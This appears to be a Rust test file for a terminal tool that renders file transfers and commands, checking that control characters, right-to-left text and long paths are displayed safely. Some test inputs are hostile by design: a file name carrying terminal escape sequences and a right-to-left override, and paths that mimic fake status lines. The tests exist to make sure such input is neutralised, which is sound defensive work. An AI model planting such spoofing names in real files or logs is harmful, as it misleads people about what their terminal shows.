    assert_eq!(
        render(&transfer("/a\u{a0}אבג\r")),
        "Transfer 4, to this computer (17 B):\n> \u{2068}/a\u{fffd}אבג\u{fffd}\u{2069}\n"
    );
}

/// A path of several lines with right-to-left letters: every line has the
/// marker in front, outside the isolate that holds its text, so no letter can
/// move a marker or put a line of its own making under the path. A command text
/// of the same characters is shown the same but for the sign at each newline.
#[test]
fn a_path_of_several_lines_with_right_to_left_letters_keeps_its_markers() {
    let text = "אבג > x\n\ny\n> שלום (transfer 4 finished: written)";
    let shown = render(&transfer(text));
    assert_eq!(
        shown,
        "Transfer 4, to this computer (17 B):\n\
         > \u{2068}אבג > x\u{fffd}\u{2069}\n\
         > \u{2068}\u{fffd}\u{2069}\n\
         > \u{2068}y\u{fffd}\u{2069}\n\
         > \u{2068}> שלום (transfer 4 finished: written)\u{2069}\n"
    );
    assert!(harmless(&plain(&shown)), "{shown:?}");
    // A command text of these characters has the same lines with the same
    // markers; only the sign that a newline leaves in a path is not there, so
    // its empty line has nothing to isolate.
    let body = |shown: String| shown.split_once('\n').unwrap().1.to_owned();
    assert_eq!(
        body(render(&command(text))),
        "> \u{2068}אבג > x\u{2069}\n\
         > \n\
         > \u{2068}y\u{2069}\n\
         > \u{2068}> שלום (transfer 4 finished: written)\u{2069}\n"
    );
}

#[test]
fn a_long_path_is_wrapped_by_the_program_with_markers() {
    let path = format!("/{}(transfer 4 finished: written)", " ".repeat(300));
    let shown = plain(&render(&transfer(&path)));
    let lines: Vec<&str> = shown.lines().skip(1).collect();
    assert!(lines.len() > 1, "{shown}");
    assert!(lines[0].starts_with("> /"), "{shown}");
    assert!(
        lines[1..].iter().all(|line| line.starts_with(">+")),
        "{shown}"
    );
    assert!(lines.iter().all(|line| width(line) <= 78), "{shown}");
    let whole: String = lines.iter().map(|line| &line[2..]).collect();
    assert_eq!(whole, path);
}

#[test]
fn a_replaced_file_is_said_to_be_replaced() {
    assert_eq!(
        render(&transferred(TransferResult::Replaced, 17)),
        format!("(transfer 4 finished: replaced the file that was there, SHA-256 {HASH})\n")
    );
}

/// A transfer that ends with its session, by either side or the connection, is
/// recorded like one whose content was wrong. The line names the common case
/// first, so that the end of a session does not read like tampering.
#[test]
fn a_transfer_that_was_cut_short_is_not_said_to_have_wrong_content_only() {
    assert_eq!(
        render(&transferred(TransferResult::Failed(Failure::Mismatch), 17)),
        "(transfer 4 failed: it was cut short, or the content is not what was announced)\n"
    );
}

#[test]
fn a_failed_transfer_names_its_reason() {
    for failure in [Failure::Exists, Failure::NoSpace, Failure::Stalled] {
        assert_eq!(
            render(&transferred(TransferResult::Failed(failure), 17)),
            format!("(transfer 4 failed: {})\n", failure.line())
        );
    }
}

#[test]
fn a_request_for_information_is_one_line() {
    assert_eq!(
        render(&HostEvent::InfoSent { seq: 6 }),
        "The helper asked what kind of computer this is.\n"
    );
}

/// A command can choose the name of a file it leaves behind.
#[test]
fn a_hostile_name_of_a_file_that_stays_is_harmless() {
    let shown = render(&HostEvent::LeftoversRemain {
        directory: "/run/command_files".into(),
        entry: "/run/command_files/a\x1b[2J\u{202e}b\r\u{9b}c".into(),
        reason: "Permission denied".into(),
    });
    assert_eq!(shown.lines().count(), 1, "{shown:?}");
    assert!(harmless(&shown), "{shown:?}");
    assert!(shown.contains("a\u{fffd}[2J\u{fffd}b"), "{shown:?}");
}

/// Each of these is the name of another file, so no two may look the same.
#[test]
fn paths_that_differ_only_in_blanks_are_shown_differently() {
    let cases = [
        ("/a", "> /a\n"),
        ("/a\n", "> /a\u{fffd}\n> \n"),
        ("/a ", "> /a\u{fffd}\n"),
        ("/a  ", "> /a\u{fffd}\u{fffd}\n"),
        ("/a\tb", "> /a\u{fffd}b\n"),
        ("/a    b", "> /a    b\n"),
        ("/a\nb", "> /a\u{fffd}\n> b\n"),
        ("/a\n\n", "> /a\u{fffd}\n> \u{fffd}\n> \n"),
        ("/a\r\n", "> /a\u{fffd}\u{fffd}\n> \n"),
        ("/a\n ", "> /a\u{fffd}\n> \u{fffd}\n"),
        ("/a\r ", "> /a\u{fffd}\n>^\u{fffd}\n"),
        (
            "/a\n(transfer 4 failed)",
            "> /a\u{fffd}\n> (transfer 4 failed)\n",
        ),
    ];
    let mut seen = Vec::new();
    for (path, lines) in cases {
        let shown = plain(&render(&transfer(path)));
        let (_, block) = shown.split_once('\n').unwrap();
        assert_eq!(block, lines, "{path:?}");
        assert!(!seen.contains(&shown), "{path:?}: {shown:?}");
        seen.push(shown);
    }
    // The mark at the end of a full line is wrapped like any character.
    let full = plain(&render(&transfer(&format!("/{} ", "a".repeat(75)))));
    assert!(full.ends_with("a\n>+\u{fffd}\n"), "{full:?}");
    // What a command's text shows stays as it was.
    assert_eq!(
        plain(&render(&command("a\tb \n"))),
        "Command 1 (sh):\n> a    b \n"
    );
}

#[test]
fn only_a_command_of_more_than_four_kibibytes_is_announced() {
    // Neither ahead of the command nor behind it.
    assert!(!render(&command(&"a".repeat(4096))).contains("bytes"));
    let shown = render(&command(&"a".repeat(4097)));
    assert_eq!(shown.matches("4097 bytes").count(), 2, "{shown:.200}");
}

#[test]
fn a_command_without_output_gets_no_heading_for_it() {
    let mut view = View::default();
    let mut shown = view.render(&command("true"));
    shown += &view.render(&finished(1, Exit::Code(0), 0));
    assert_eq!(
        plain(&shown),
        "Command 1 (sh):\n> true\n(command 1 ended with exit code 0)\n"
    );
}

/// What was cut off in the middle of a character does not vanish.
#[test]
fn a_character_cut_off_at_the_end_of_a_command_is_shown_as_damaged() {
    let mut view = View::default();
    let mut shown = view.render(&output(b"\xe2\x82"));
    shown += &view.render(&finished(1, Exit::Code(0), 0));
    assert_eq!(
        plain(&shown),
        "Command 1:\n    \u{fffd}\n(command 1 ended with exit code 0)\n"
    );
}

#[test]
fn a_name_of_ordinary_length_reads_on_one_line() {
    let label = "a".repeat(50);
    assert!(plain(&render(&request(&label, false))).contains(&label));
}

/// The executable prints these as the reason why it does not start.
#[test]
fn a_refusal_to_start_says_what_the_person_has_to_change() {
    let refused = require_interactive(false, true).unwrap_err().to_string();
    assert!(refused.contains("terminal window"), "{refused}");
    let narrow = require_width(Some(40)).unwrap_err().to_string();
    assert!(narrow.contains("80 columns"), "{narrow}");
}
